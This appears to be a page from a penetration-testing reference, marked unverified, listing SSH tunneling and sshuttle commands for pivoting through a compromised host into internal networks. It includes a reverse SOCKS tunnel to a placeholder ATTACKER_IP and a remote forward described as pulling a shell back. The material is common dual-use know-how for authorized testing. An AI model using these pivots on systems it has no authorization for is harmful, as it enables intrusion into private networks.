---
title: SSH tunnels and sshuttle
description: Dynamic SOCKS, local and remote port forwards, reverse SOCKS, jump hosts, and sshuttle — when you have SSH credentials or a key for the pivot.
status: unverified
origin: tunneling/tunneling-pivoting.md §1, §8
related:
  - tunneling-and-pivoting/relays
  - tunneling-and-pivoting/chisel
---

## SSH tunnels (when you have SSH creds/key to the pivot)

```bash
# Dynamic SOCKS proxy (best general-purpose pivot)
ssh -D 1080 -N -f USER@PIVOT_IP            # SOCKS5 on 127.0.0.1:1080
# Then set /etc/proxychains4.conf:  socks5 127.0.0.1 1080

# Local port forward:  your :8080 -> internal TARGET:80 via pivot
ssh -L 8080:TARGET_IP:80 -N USER@PIVOT_IP

# Remote port forward:  pivot :9001 -> your :9001 (pull a shell/service back)
ssh -R 9001:127.0.0.1:9001 -N USER@PIVOT_IP

# Reverse SOCKS from a pivot you SSH *out* from (pivot has no inbound SSH)
ssh -R 1080 USER@ATTACKER_IP               # SOCKS on attacker side (OpenSSH 7.6+)

# Keepalive / robustness flags
ssh -o ServerAliveInterval=60 -o ExitOnForwardFailure=yes ...
```

Jump through multiple hops:
```bash
ssh -J user@HOST1,user@HOST2 user@HOST3
ssh -L 8080:TARGET:80 -J user@PIVOT1 user@PIVOT2
```

## sshuttle (VPN-like over SSH, no config on target)

```bash
sshuttle -r USER@PIVOT_IP 10.10.20.0/24 --dns
```
